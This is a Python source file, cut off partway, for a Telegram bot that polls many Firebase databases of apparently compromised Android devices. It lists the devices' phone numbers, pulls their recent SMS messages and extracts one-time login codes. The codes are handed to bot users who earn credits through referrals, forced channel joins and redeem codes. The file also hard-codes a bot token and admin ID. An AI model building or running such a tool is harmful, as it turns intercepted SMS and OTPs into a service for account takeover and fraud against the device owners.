import sys
sys.dont_write_bytecode = True
#!/usr/bin/env python3
"""
Firebase SMS Dashboard Bot — FINAL
- Multi-Firebase (40)
- Force Join + Captcha Verification (Inline + Text fallback)
- New / Fresh vs Old Number Analytics per Firebase & Overall
- Referral System (1 refer = 3 hours)
- Channel leave -> referrer access revoke
- Admin unlimited access
- SMS monitor auto-stop on access revoke / idle timeout (10 min)
- Admin Gift Access (single user / all users)
"""

import os
import re
import json
import time
import asyncio
import logging
import gc
gc.set_threshold(400, 10, 10)
import random
from html import escape as html_escape
from collections import Counter
from datetime import datetime
from typing import Optional, Dict, List, Tuple, Set

import aiohttp
from telegram import (
    Bot,
    Update,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    KeyboardButton,
    ReplyKeyboardMarkup,
)
from telegram.error import RetryAfter
from telegram.ext import (
    ApplicationHandlerStop,
    Application,
    CommandHandler,
    CallbackQueryHandler,
    MessageHandler,
    filters,
    ContextTypes,
)

# ============================================================
# CONFIG
# ============================================================
BOT_TOKEN = "8860987330:AAFeQrwjX-LZ7afGg34Qcc1QosVjJTKslME"
ADMIN_IDS = [7275943377]

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)s | %(name)s | %(message)s",
)
logger = logging.getLogger("FirebaseSMSBot")

logging.getLogger("httpx").setLevel(logging.WARNING)
logging.getLogger("httpcore").setLevel(logging.WARNING)
logging.getLogger("telegram.ext._utils.networkloop").setLevel(logging.WARNING)
import warnings
warnings.filterwarnings("ignore", message=".*coroutine.*GeneratorExit.*")


# ============================================================
# CONSTANTS
# ============================================================
FB_REQUEST_TIMEOUT = 4
FB_RETRY_MAX = 0
FB_RETRY_BACKOFF = 0.4
FB_CLIENTS_MAX_BYTES = int(1.5 * 1024 * 1024)
FB_MESSAGES_LIMIT = 5
MAX_FIREBASES = 999999
CLEANUP_INTERVAL = 60
SMS_MONITOR_INTERVAL = 3
SMS_MONITOR_DURATION = 300
SMS_MONITOR_IDLE_TIMEOUT = 600  # 10 minutes no button tap -> auto stop
ADMIN_PANEL_EDIT_INTERVAL = 5
WELCOME_IMAGE_URL = "https://i.ibb.co/CK3s8vzR/Gemini-Generated-Image-en17gcen17gcen17.png"

# Referral
REFERRAL_CREDITS = 3
WELCOME_FREE_CREDITS = 1
REDEEM_CODES_DB: Dict[str, dict] = {}

# Gift
GIFT_MAX_CREDITS = 100000

# Files
FORCE_JOIN_FILE = os.getenv("FORCE_JOIN_FILE", "force_join_channels.json")
USER_IDS_FILE = os.getenv("USER_IDS_FILE", "bot_users.json")
MAINTENANCE_FILE = os.getenv("MAINTENANCE_FILE", "maintenance_mode.json")
GLOBAL_FB_FILE = os.getenv("GLOBAL_FB_FILE", "global_firebases.json")
GLOBAL_DEVICE_CACHE_FILE = os.getenv("GLOBAL_DEVICE_CACHE_FILE", "global_devices_cache.json")
CAPTCHA_STATE_FILE = os.getenv("CAPTCHA_STATE_FILE", "captcha_state.json")
REFERRAL_DB_FILE = os.getenv("REFERRAL_DB_FILE", "referrals.json")
SEEN_NUMBERS_FILE = os.getenv("SEEN_NUMBERS_FILE", "seen_numbers_cache.json")
ALL_DATA_FILE = os.getenv("ALL_DATA_FILE", "bot_all_data.json")

ACCESS_CHECK_INTERVAL = 600
ADMIN_DEVICE_REFRESH_INTERVAL = 600

DEFAULT_CHANNELS = [
    {"id": "@muzammillbhai", "label": "@muzammillbhai", "url": "https://t.me/muzammillbhai"},
    {"id": "@muzammillgiveway", "label": "@muzammillgiveway", "url": "https://t.me/muzammillgiveway"},
    {"id": "@themuzammilgroup", "label": "@themuzammilgroup", "url": "https://t.me/themuzammilgroup"},
]


# ============================================================
# FILE HELPERS
# ============================================================
def _load_required_channels():
    try:
        with open(FORCE_JOIN_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if isinstance(saved, list):
            return [item for item in saved if isinstance(item, dict) and item.get("id")]
    except (FileNotFoundError, json.JSONDecodeError, OSError):
        pass
    return list(DEFAULT_CHANNELS)


def _save_required_channels():
    _save_all_data_single_file()


def _load_user_ids():
    try:
        with open(USER_IDS_FILE, "r", encoding="utf-8") as fh:
            values = json.load(fh)
        return {int(value) for value in values}
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError, ValueError):
        return set()


def _save_user_ids():
    _save_all_data_single_file()


def _load_maintenance_mode() -> bool:
    try:
        with open(MAINTENANCE_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        return bool(saved.get("enabled", False)) if isinstance(saved, dict) else bool(saved)
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        return False


def _save_maintenance_mode():
    _save_all_data_single_file()


def _load_captcha_enabled() -> bool:
    try:
        with open(CAPTCHA_STATE_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        return bool(saved.get("enabled", True)) if isinstance(saved, dict) else True
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        return True


def _save_captcha_enabled():
    _save_all_data_single_file()


def _load_global_firebases():
    try:
        with open(GLOBAL_FB_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if not isinstance(saved, list):
            return []
        out = []
        for i, item in enumerate(saved):
            if isinstance(item, dict) and item.get("url"):
                u = str(item["url"]).strip().rstrip("/")
                while u.endswith(".json"):
                    u = u[:-5].rstrip("/")
                if "firebaseio.com" in u or "firebasedatabase.app" in u:
                    tag = str(item.get("tag") or f"FB{i + 1}")
                    out.append((u, tag))
        return out
    except Exception:
        return []


def _save_global_firebases():
    _save_all_data_single_file()


def _retag_global_firebases():
    global global_fb_list
    global_fb_list = [(url, f"FB{i + 1}") for i, (url, _) in enumerate(global_fb_list)]


def _load_seen_numbers() -> Set[str]:
    try:
        with open(SEEN_NUMBERS_FILE, "r", encoding="utf-8") as fh:
            data = json.load(fh)
        if isinstance(data, list):
            return {str(x).strip() for x in data if str(x).strip()}
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        pass
    return set()


def _save_seen_numbers():
    _save_all_data_single_file()


# ============================================================
# GLOBAL STATE
# ============================================================
REQUIRED_CHANNELS = _load_required_channels()
maintenance_mode = _load_maintenance_mode()
captcha_enabled = _load_captcha_enabled()
global_fb_list = _load_global_firebases()
seen_numbers_registry: Set[str] = _load_seen_numbers()
_last_refresh_time: float = time.monotonic()

known_users = _load_user_ids()
user_access_state: Dict[int, bool] = {}
verified_access_users: Set[int] = set()

# ---- Referral DB ----
_referral_lock = asyncio.Lock()


def _load_referral_db() -> Dict[str, dict]:
    try:
        with open(REFERRAL_DB_FILE, "r", encoding="utf-8") as fh:
            data = json.load(fh)
        if isinstance(data, dict):
            return data
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        pass
    return {}


def _save_referral_db():
    _save_all_data_single_file()


REFERRAL_DB: Dict[str, dict] = _load_referral_db()

_PHONE_PATTERNS = [
    re.compile(r'\b(?:\+91|91|0)?([6-9]\d{9})\b'),
    re.compile(r'\b(?:phone|mobile|number)[\s:]*([6-9]\d{9})\b', re.IGNORECASE),
    re.compile(r'[^0-9]([6-9]\d{9})[^0-9]'),
    re.compile(r'(\+91[-\s]?[6-9][0-9]{9})'),
    re.compile(r'(?:\b91)([6-9][0-9]{9})\b'),
    re.compile(r'(?:^|\s|:)([6-9][0-9]{9})(?:\s|$|\.)'),
]


# ============================================================
# CREDITS, REFERRAL & REDEEM CODE HELPERS
# ============================================================
def _ensure_user_record(user_id: int) -> dict:
    uid = str(user_id)
    if uid not in REFERRAL_DB:
        REFERRAL_DB[uid] = {
            "credits": WELCOME_FREE_CREDITS,
            "welcome_bonus_given": True,
            "referrals": [],
            "referred_by": None,
            "referral_count": 0,
            "captcha_verified": False,
        }
        _save_referral_db()
    else:
        rec = REFERRAL_DB[uid]
        if "credits" not in rec:
            # Migrate any legacy active access to at least 1 credit
            legacy_exp = float(rec.get("access_expires_at", 0.0) or 0.0)
            rec["credits"] = 3 if legacy_exp > time.time() else WELCOME_FREE_CREDITS
            rec["welcome_bonus_given"] = True
        rec.setdefault("credits", 0)
        rec.setdefault("welcome_bonus_given", True)
        rec.setdefault("referrals", [])
        rec.setdefault("referred_by", None)
        rec.setdefault("referral_count", len(rec.get("referrals", [])))
        rec.setdefault("captcha_verified", False)
    return REFERRAL_DB[uid]


def get_credits(user_id: int) -> int:
    if user_id in ADMIN_IDS:
        return 999999
    rec = _ensure_user_record(user_id)
    return max(0, int(rec.get("credits", 0) or 0))


def has_access(user_id: int) -> bool:
    if user_id in ADMIN_IDS:
        return True
    return get_credits(user_id) > 0


def format_remaining_time(user_id: int) -> str:
    if user_id in ADMIN_IDS:
        return "Unlimited ♾️"
    c = get_credits(user_id)
    return f"{c} Credit{'s' if c != 1 else ''}" if c > 0 else "0 Credits (Empty)"


def grant_access(user_id: int, credits_to_add: int):
    rec = _ensure_user_record(user_id)
    rec["credits"] = max(0, int(rec.get("credits", 0) or 0) + int(credits_to_add))
    _save_referral_db()


def deduct_credit(user_id: int, amount: int = 1) -> bool:
    if user_id in ADMIN_IDS:
        return True
    rec = _ensure_user_record(user_id)
    cur = int(rec.get("credits", 0) or 0)
    if cur < amount:
        return False
    rec["credits"] = cur - amount
    _save_referral_db()
    return True


def revoke_access(user_id: int):
    rec = _ensure_user_record(user_id)
    rec["credits"] = 0
    _save_referral_db()


def create_redeem_code(code: str, credits: int, max_uses: int) -> str:
    clean = re.sub(r"[^A-Za-z0-9_-]", "", str(code or "").strip().upper())
    if not clean or clean == "AUTO":
        clean = "OTP" + "".join(random.choices("ABCDEFGHJKLMNPQRSTUVWXYZ23456789", k=6))
    REDEEM_CODES_DB[clean] = {
        "credits": max(1, int(credits)),
        "max_uses": max(1, int(max_uses)),
        "used_by": [],
        "created_at": datetime.now().strftime("%Y-%m-%d %H:%M"),
    }
    _save_all_data_single_file(force=True)
    return clean


def claim_redeem_code(user_id: int, raw_code: str) -> Tuple[bool, str]:
    clean = re.sub(r"[^A-Za-z0-9_-]", "", str(raw_code or "").strip().upper())
    if not clean or clean not in REDEEM_CODES_DB:
        return False, "❌ Invalid ya expired redeem code."
    entry = REDEEM_CODES_DB[clean]
    used_by = entry.setdefault("used_by", [])
    if user_id in used_by:
        return False, "⚠️ Aap yeh redeem code pehle hi claim kar chuke ho."
    max_uses = int(entry.get("max_uses", 1))
    if len(used_by) >= max_uses:
        return False, "⚠️ Is redeem code ki limit poori ho chuki hai."
    add_c = max(1, int(entry.get("credits", 1)))
    used_by.append(user_id)
    grant_access(user_id, add_c)
    _save_all_data_single_file(force=True)
    return True, f"🎉 Code <code>{html_escape(clean)}</code> claimed!\n💎 +{add_c} Credits added.\n💰 New Balance: <b>{get_credits(user_id)} Credits</b>"


async def process_referral(referrer_id: int, referred_id: int) -> dict:
    async with _referral_lock:
        if referrer_id == referred_id:
            return {"success": False, "reason": "self_referral"}
        if referrer_id in ADMIN_IDS:
            return {"success": False, "reason": "admin_referrer"}
        if str(referrer_id) not in REFERRAL_DB:
            return {"success": False, "reason": "invalid_referrer"}
        ref_rec = _ensure_user_record(referrer_id)
        new_rec = _ensure_user_record(referred_id)
        if new_rec.get("referred_by") is not None:
            return {"success": False, "reason": "already_referred"}
        if referred_id in ref_rec.get("referrals", []):
            return {"success": False, "reason": "duplicate"}
        ref_rec["credits"] = int(ref_rec.get("credits", 0) or 0) + REFERRAL_CREDITS
        ref_rec.setdefault("referrals", []).append(referred_id)
        ref_rec["referral_count"] = len(ref_rec["referrals"])
        new_rec["referred_by"] = referrer_id
        _save_referral_db()
        return {
            "success": True,
            "reason": "ok",
            "referrer_remaining": format_remaining_time(referrer_id),
        }


async def check_referred_user_left(referred_id: int):
    """When a referred user leaves channel, deduct referral credits from referrer."""
    try:
        async with _referral_lock:
            uid = str(referred_id)
            if uid not in REFERRAL_DB:
                return None
            rec = REFERRAL_DB[uid]
            referrer_id = rec.get("referred_by")
            if not referrer_id:
                return None
            referrer_uid = str(referrer_id)
            if referrer_uid not in REFERRAL_DB:
                return None
            ref_rec = REFERRAL_DB[referrer_uid]
            if referred_id not in ref_rec.get("referrals", []):
                return None
            ref_rec["referrals"] = [
                r for r in ref_rec.get("referrals", []) if r != referred_id
            ]
            ref_rec["referral_count"] = len(ref_rec["referrals"])
            ref_rec["credits"] = max(0, int(ref_rec.get("credits", 0) or 0) - REFERRAL_CREDITS)
            rec["referred_by"] = None
            _save_referral_db()
            logger.info(
                "[REFERRAL] User %s left channel -> deducted %s credits from referrer %s",
                referred_id, REFERRAL_CREDITS, referrer_id
            )
            return referrer_id
    except Exception as exc:
        logger.error("[REFERRAL] check_referred_user_left error: %s", exc)
        return None


# ============================================================
# FIREBASE HELPERS
# ============================================================
def normalize_fb_url(url: str) -> Optional[str]:
    try:
        if not url or not isinstance(url, str):
            return None
        u = url.strip()
        if not u.startswith("http"):
            return None
        if "firebaseio.com" not in u and "firebasedatabase.app" not in u:
            return None
        u = u.rstrip("/")
        while u.endswith(".json"):
            u = u[:-5].rstrip("/")
        return u
    except Exception:
        return None


def _load_global_device_cache():
    try:
        with open(GLOBAL_DEVICE_CACHE_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if not isinstance(saved, dict) or not isinstance(saved.get("devices"), dict):
            return {
                "devices": {}, "online_count": 0, "offline_count": 0,
                "fresh_count": 0, "old_count": 0,
                "per_fb": {}, "updated_at": "",
            }
        saved.setdefault("per_fb", {})
        saved.setdefault("fresh_count", 0)
        saved.setdefault("old_count", 0)
        return saved
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        return {
            "devices": {}, "online_count": 0, "offline_count": 0,
            "fresh_count": 0, "old_count": 0,
            "per_fb": {}, "updated_at": "",
        }


def _save_global_device_cache(cache):
    # Keep cache in RAM only to save shared hosting disk I/O & storage
    return


global_device_cache = _load_global_device_cache()


def fb_host_short(url: str) -> str:
    try:
        s = url.replace("https://", "").replace("http://", "")
        s = s.replace(".firebaseio.com", "").replace(".firebasedatabase.app", "")
        return s.split(".")[0][:30]
    except Exception:
        return url[:30]


def build_fb_endpoint(base_url: str, path: str = "", query: str = "") -> str:
    base = base_url.rstrip("/")
    p = (path or "").strip("/")
    q = (query or "").strip().lstrip("?")
    url = f"{base}/{p}/.json" if p else f"{base}/.json"
    if q:
        url += f"?{q}"
    return url


async def fb_get_json(session, url, *, timeout=FB_REQUEST_TIMEOUT,
                      max_bytes=FB_CLIENTS_MAX_BYTES, retries=FB_RETRY_MAX):
    last_err = ""
    for attempt in range(retries + 1):
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=timeout)) as resp:
                status = resp.status
                if status == 413:
                    return None, "TOO_LARGE", "HTTP 413"
                cl = resp.headers.get("Content-Length")
                if cl and cl.isdigit() and int(cl) > max_bytes:
                    return None, "TOO_LARGE", f"CL {cl}"
                body = b""
                async for chunk in resp.content.iter_chunked(8192):
                    body += chunk
                    if len(body) > max_bytes:
                        return None, "TOO_LARGE", "too big"
                text = body.decode("utf-8", errors="ignore").strip()
                if status in (401, 403):
                    return None, "ACCESS_DENIED", f"HTTP {status}"
                if status == 404:
                    return None, "NOT_FOUND", "HTTP 404"
                if status in (408, 504):
                    last_err = f"HTTP {status}"
                    if attempt < retries:
                        await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                        continue
                    return None, "TIMEOUT", last_err
                if status == 429 or 500 <= status < 600:
                    last_err = f"HTTP {status}"
                    if attempt < retries:
                        await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                        continue
                    return None, "HTTP_ERROR", last_err
                if status >= 400:
                    return None, "HTTP_ERROR", f"HTTP {status}"
                if not text or text == "null":
                    return None, "EMPTY_DATA", "null/empty"
                try:
                    data = json.loads(text)
                except json.JSONDecodeError:
                    return None, "INVALID_JSON", "json decode"
                if data is None:
                    return None, "EMPTY_DATA", "null"
                return data, "SUCCESS", ""
        except asyncio.TimeoutError:
            last_err = "timeout"
            if attempt < retries:
                await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                continue
            return None, "TIMEOUT", last_err
        except aiohttp.ClientError as e:
            last_err = f"{type(e).__name__}"
            if attempt < retries:
                await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                continue
            return None, "CONNECTION_ERROR", last_err
        except Exception as e:
            return None, "OTHER_ERROR", str(e)[:80]
    return None, "OTHER_ERROR", last_err or "retries exhausted"


def _get_device_name(info, cid):
    if not isinstance(info, dict):
        return cid
    for key in ("modelName", "model", "deviceName", "name"):
        v = info.get(key)
        if v and str(v).strip() and str(v) != "-":
            return str(v).strip()
    return cid


def _get_mob_no(info):
    if not isinstance(info, dict):
        return ""
    raw = (info.get("mobNo") or info.get("mob_no") or info.get("mobile")
           or info.get("phoneNumber") or info.get("phone") or "")
    if not raw:
        return ""
    digits = re.sub(r"\D", "", str(raw))
    if len(digits) == 12 and digits.startswith("91"):
        digits = digits[2:]
    elif len(digits) == 11 and digits.startswith("0"):
        digits = digits[1:]
    if len(digits) == 10 and digits[0] in "6789":
        return digits
    return ""


def _newest_messages(msgs, limit=FB_MESSAGES_LIMIT):
    if not isinstance(msgs, dict):
        return []
    try:
        keys = sorted(msgs.keys(), key=lambda x: int(x), reverse=True)
    except (TypeError, ValueError):
        keys = list(msgs.keys())[::-1]
    return [msgs[k] for k in keys[:limit] if isinstance(msgs.get(k), dict)]


def _newest_with_keys(msgs, limit=FB_MESSAGES_LIMIT):
    if isinstance(msgs, list):
        out = []
        for i, value in list(enumerate(msgs))[-limit:][::-1]:
            if isinstance(value, dict):
                out.append((str(i), value))
        return out
    if not isinstance(msgs, dict):
        return []

    def _sort_token(k):
        s = str(k)
        try:
            return (0, int(s), "")
        except (TypeError, ValueError):
            return (1, 0, s)

    keys = sorted(msgs.keys(), key=_sort_token, reverse=True)
    out = []
    for k in keys[:limit]:
        v = msgs.get(k)
        if isinstance(v, dict):
            out.append((str(k), v))
    return out


def _extract_msg_body(m: dict) -> str:
    if not isinstance(m, dict):
        return ""
    for key in ("body", "message", "msg", "text", "content",
                "sms", "smsBody", "messageBody", "SMS", "msgBody"):
        v = m.get(key)
        if v is not None and str(v).strip():
            return str(v).strip()
    return ""


def _extract_msg_sender(m: dict) -> str:
    if not isinstance(m, dict):
        return "Unknown"
    for key in ("sender", "from", "address", "number", "phone",
                "phoneNumber", "mobile", "mobNo", "src", "originator",
                "senderNumber", "fromNumber"):
        v = m.get(key)
        if v is not None and str(v).strip():
            return str(v).strip()
    return "Unknown"


def _extract_msg_time(m: dict, fallback_key: str = "") -> str:
    if isinstance(m, dict):
        for key in ("time", "timestamp", "date", "receivedTime", "received_at",
                    "sentTime", "dateTime", "createdAt"):
            v = m.get(key)
            if v is not None and str(v).strip():
                return _format_time(v)
    if fallback_key:
        return _format_time(fallback_key)
    return "Unknown"


def _extract_otp(body: str) -> Optional[str]:
    if not body:
        return None
    text = str(body).replace("\u200b", " ").replace("\u00a0", " ")

    patterns = [
        r'\b(?:OTP|code|verification|verify|login|passcode)\D{0,20}(\d{4,8})\b',
        r'\b(\d{4,8})\b(?:\D{0,20})(?:OTP|code|verification|verify|login)\b',
    ]

    for pattern in patterns:
        match = re.search(pattern, text, re.IGNORECASE)
        if match:
            try:
                candidate = match.group(1)
                if candidate and candidate.isdigit() and 4 <= len(candidate) <= 8:
                    return candidate
            except Exception:
                pass

    return None


def _otp_short_message(sender: str, body: str) -> str:
    parts = [part for part in re.split(r"[-_\s]+", str(sender)) if part]
    brand = "SMS"
    for part in parts:
        p = part.strip()
        if len(p) >= 3 and p.upper() not in ("S", "VM", "MSG", "SMS"):
            brand = p
            break
    return f"{brand.title()} login code received."


def extract_phone_from_messages(msgs) -> Optional[str]:
    try:
        if not isinstance(msgs, dict):
            return None
        counts = Counter()
        for m in _newest_messages(msgs, limit=15):
            if not isinstance(m, dict):
                continue
            text = _extract_msg_body(m)
            for pat in _PHONE_PATTERNS:
                for num in pat.findall(text):
                    d = re.sub(r'\D', '', num)
                    if len(d) == 10 and d[0] in '6789':
                        counts[d] += 1
                    elif len(d) == 12 and d.startswith('91') and d[2] in '6789':
                        counts[d[2:]] += 1
        return counts.most_common(1)[0][0] if counts else None
    except Exception:
        return None


# ============================================================
# FIREBASE FETCH & FRESH/OLD NUMBER ANALYTICS
# ============================================================
async def _try_fetch_clients(session, fb_url: str):
    data, status, _ = await fb_get_json(session, build_fb_endpoint(fb_url, ""))
    if status == "SUCCESS" and isinstance(data, dict):
        clients = None
        if isinstance(data.get("clients"), dict):
            clients = data["clients"]
        elif isinstance(data.get("devices"), dict):
            clients = data["devices"]
        messages = data.get("messages") if isinstance(data.get("messages"), dict) else {}
        if isinstance(clients, dict) and clients:
            return clients, messages
    (cdata, cst, _), (ddata, dst, _) = await asyncio.gather(
        fb_get_json(session, build_fb_endpoint(fb_url, "clients"),
                    max_bytes=FB_CLIENTS_MAX_BYTES, retries=0),
        fb_get_json(session, build_fb_endpoint(fb_url, "devices"),
                    max_bytes=FB_CLIENTS_MAX_BYTES, retries=0),
    )
    if cst == "SUCCESS" and isinstance(cdata, dict) and cdata:
        return cdata, {}
    if dst == "SUCCESS" and isinstance(ddata, dict) and ddata:
        return ddata, {}
    return {}, {}


async def _fetch_phone_lookup(session, fb_url: str, cid: str):
    try:
        murl = build_fb_endpoint(fb_url, f"messages/{cid}",
                                 query='orderBy="$key"&limitToLast=15')
        fetched, status, _ = await fb_get_json(
            session, murl, max_bytes=FB_CLIENTS_MAX_BYTES,
            timeout=min(FB_REQUEST_TIMEOUT, 4), retries=0)
        if status == "SUCCESS" and isinstance(fetched, dict):
            return cid, extract_phone_from_messages(fetched)
    except Exception:
        pass
    return cid, None


async def fetch_devices_from_one(fb_url: str, fb_tag: str,
                                 only_online: bool = True,
                                 prefetched=None) -> Dict[str, dict]:
    session = await get_shared_session()
    result = {}
    try:
        clients, messages_node = prefetched or await _try_fetch_clients(session, fb_url)
        if not clients:
            return {}
        phone_lookups = {}
        lookup_ids = [
            str(cid) for cid, info in clients.items()
            if isinstance(info, dict)
            and (not only_online or info.get("status") is True)
            and not _get_mob_no(info)
            and not isinstance(messages_node.get(cid), dict)
        ][:12]
        if lookup_ids:
            lookup_results = await asyncio.gather(*[
                _fetch_phone_lookup(session, fb_url, cid) for cid in lookup_ids
            ], return_exceptions=True)
            phone_lookups = {
                cid: phone for result_item in lookup_results
                if isinstance(result_item, tuple)
                for cid, phone in [result_item]
                if phone
            }
        for cid, info in clients.items():
            try:
                if not isinstance(info, dict):
                    continue
                is_online = info.get("status") is True
                if only_online and not is_online:
                    continue
                if not only_online and is_online:
                    continue
                phone = _get_mob_no(info)
                if not phone:
                    m_data = messages_node.get(cid) if isinstance(messages_node, dict) else None
                    if not isinstance(m_data, dict):
                        try:
                            ext = phone_lookups.get(str(cid))
                            if ext:
                                phone = ext
                        except Exception:
                            pass
                    if isinstance(m_data, dict) and m_data:
                        ext = extract_phone_from_messages(m_data)
                        if ext:
                            phone = ext
                if not phone:
                    continue
                prefixed_id = f"{fb_tag}|{cid}"
                result[prefixed_id] = {
                    "name": _get_device_name(info, cid),
                    "phone": phone,
                    "raw": {"network": info.get("network") or info.get("operator") or "—", "android": info.get("android") or info.get("androidVersion") or "—", "battery": info.get("battery") or "—"},
                    "online": is_online,
                    "fb_url": fb_url,
                    "fb_tag": fb_tag,
                    "real_cid": cid,
                }
            except Exception:
                continue
        return result
    finally:
        pass


async def fetch_counts_and_freshness_from_one(
    fb_url: str, fb_tag: str, prefetched=None
) -> Tuple[int, int, int, int]:
    """Return (online, offline, fresh_numbers, old_numbers) for one Firebase."""
    session = await get_shared_session()
    online = 0
    offline = 0
    fresh_nums = 0
    old_nums = 0
    try:
        clients, messages_node = prefetched or await _try_fetch_clients(session, fb_url)
        if not clients:
            return 0, 0, 0, 0
        for cid, info in clients.items():
            try:
                if not isinstance(info, dict):
                    continue
                is_online = info.get("status") is True
                if is_online:
                    online += 1
                else:
                    offline += 1
                phone = _get_mob_no(info)
                if not phone and isinstance(messages_node, dict):
                    m_data = messages_node.get(cid)
                    if isinstance(m_data, dict) and m_data:
                        phone = extract_phone_from_messages(m_data) or ""
                if phone:
                    key = f"{fb_tag}:{phone}"
                    if phone in seen_numbers_registry or key in seen_numbers_registry:
                        old_nums += 1
                    else:
                        fresh_nums += 1
                        if len(seen_numbers_registry) > 5000:
                            seen_numbers_registry.clear()
                        seen_numbers_registry.add(phone)
                        seen_numbers_registry.add(key)
            except Exception:
                continue
        return online, offline, fresh_nums, old_nums
    finally:
        pass


async def fetch_counts_all_firebases(
    fb_list: List[tuple], prefetched=None
) -> Tuple[int, int, int, int, Dict[str, dict]]:
    prefetched = prefetched or {}
    tasks = [
        fetch_counts_and_freshness_from_one(url, tag, prefetched=prefetched.get(url))
        for url, tag in fb_list
    ]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    total_online = 0
    total_offline = 0
    total_fresh = 0
    total_old = 0
    per_fb: Dict[str, dict] = {}
    for (url, tag), r in zip(fb_list, results):
        if isinstance(r, Exception) or not r:
            per_fb[tag] = {"online": 0, "offline": 0, "fresh": 0, "old": 0}
            continue
        on_c, off_c, fr_c, ol_c = r
        per_fb[tag] = {"online": on_c, "offline": off_c, "fresh": fr_c, "old": ol_c}
        total_online += on_c
        total_offline += off_c
        total_fresh += fr_c
        total_old += ol_c
    if total_fresh > 0 or total_old > 0:
        _save_seen_numbers()
    return total_online, total_offline, total_fresh, total_old, per_fb


async def fetch_devices_all_firebases(fb_list: List[tuple],
                                       only_online: bool = True,
                                       max_per_fb: int = 20,
                                       prefetched=None) -> Dict[str, dict]:
    prefetched = prefetched or {}
    tasks = [fetch_devices_from_one(url, tag, only_online,
                                     prefetched=prefetched.get(url))
             for url, tag in fb_list]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    merged = {}
    for r in results:
        if isinstance(r, Exception) or not r:
            continue
        for k, v in list(r.items())[:max_per_fb]:
            merged[k] = v
    return merged


async def refresh_global_device_cache():
    global global_device_cache, _last_refresh_time
    if not global_fb_list:
        global_device_cache = {
            "devices": {}, "online_count": 0, "offline_count": 0,
            "fresh_count": 0, "old_count": 0,
            "per_fb": {},
            "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        }
        _save_global_device_cache(global_device_cache)
        _last_refresh_time = time.monotonic()
        return global_device_cache
    try:
        devices, online_count, offline_count, fresh_count, old_count, per_fb = await _refresh_staggered_batch(
            global_fb_list, batch_size=20)
        dead_fb_tags.clear()
        for _u, _t in global_fb_list:
            _c = (per_fb or {}).get(_t) or {}
            if int(_c.get("online", 0)) == 0 and int(_c.get("offline", 0)) == 0:
                dead_fb_tags.add(_t)
        global_device_cache = {
            "devices": devices or {},
            "online_count": len(devices or {}),
            "raw_online_count": online_count,
            "offline_count": offline_count,
            "fresh_count": fresh_count,
            "old_count": old_count,
            "per_fb": per_fb or {},
            "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        }
        _save_global_device_cache(global_device_cache)
        _last_refresh_time = time.monotonic()
    except Exception as exc:
        logger.error("global device cache refresh failed: %s", exc)
    return global_device_cache


async def _global_device_refresh_loop():
    # Disabled heavy full-panel background loop to protect shared hosting RAM/CPU/Disk
    while True:
        await asyncio.sleep(3600)


async def fetch_last_sms(fb_url: str, device_id: str, limit: int = FB_MESSAGES_LIMIT):
    session = await get_shared_session()
    try:
        url = build_fb_endpoint(fb_url, f"messages/{device_id}",
                                query=f'orderBy="$key"&limitToLast={limit}')
        data, status, _ = await fb_get_json(session, url)
        if status == "SUCCESS" and isinstance(data, (dict, list)):
            return _newest_with_keys(data, limit=limit)
        url = build_fb_endpoint(fb_url, f"messages/{device_id}")
        data, status, _ = await fb_get_json(session, url)
        if status != "SUCCESS" or not isinstance(data, (dict, list)):
            return []
        return _newest_with_keys(data, limit=limit)
    finally:
        pass


# ============================================================
# SESSION STORE
# ============================================================
user_sessions: Dict[int, dict] = {}
sms_monitor_tasks: Dict[int, asyncio.Task] = {}
sms_monitor_state: Dict[int, dict] = {}
admin_panel_live_tasks: Dict[int, asyncio.Task] = {}
bot_instance: Optional[Bot] = None
BOT_USERNAME: str = "Otp_random_bot"


# ============================================================
# FORCE JOIN HELPERS
# ============================================================
def _is_member_status(status: str) -> bool:
    return status in {"member", "administrator", "creator"}


async def get_unjoined_channels(bot, user_id: int) -> List[dict]:
    unjoined = []
    if user_id in ADMIN_IDS:
        return unjoined
    for channel in REQUIRED_CHANNELS:
        try:
            member = await bot.get_chat_member(chat_id=channel["id"], user_id=user_id)
            if not _is_member_status(member.status):
                unjoined.append(channel)
        except Exception:
            unjoined.append(channel)
    return unjoined


async def check_force_join(bot, user_id: int) -> bool:
    if user_id in ADMIN_IDS:
        return True
    if not REQUIRED_CHANNELS:
        return True
    for channel in REQUIRED_CHANNELS:
        try:
            member = await bot.get_chat_member(chat_id=channel["id"], user_id=user_id)
            if not _is_member_status(member.status):
                return False
        except Exception:
            return False
    return True


async def _check_required_channels(bot, uid: int):
    missing = []
    for channel in REQUIRED_CHANNELS:
        try:
            member = await bot.get_chat_member(chat_id=channel["id"], user_id=uid)
            if not _is_member_status(member.status):
                missing.append(channel["label"])
        except Exception as exc:
            logger.warning("force join check failed for %s: %s", channel["id"], exc)
            missing.append(channel["label"])
    return not missing, missing


def build_dynamic_force_join_keyboard(unjoined_channels: List[dict]) -> InlineKeyboardMarkup:
    rows: List[List[InlineKeyboardButton]] = []
    styles = ["danger", "primary", "danger", "primary"]
    for i, c in enumerate(unjoined_channels):
        style = styles[i % len(styles)]
        try:
            btn = InlineKeyboardButton(
                text=f"𝗝𝗢𝗜𝗡 {c.get('label','CHANNEL')[:25]}",
                url=c["url"],
                api_kwargs={"style": style}
            )
        except TypeError:
            btn = InlineKeyboardButton(
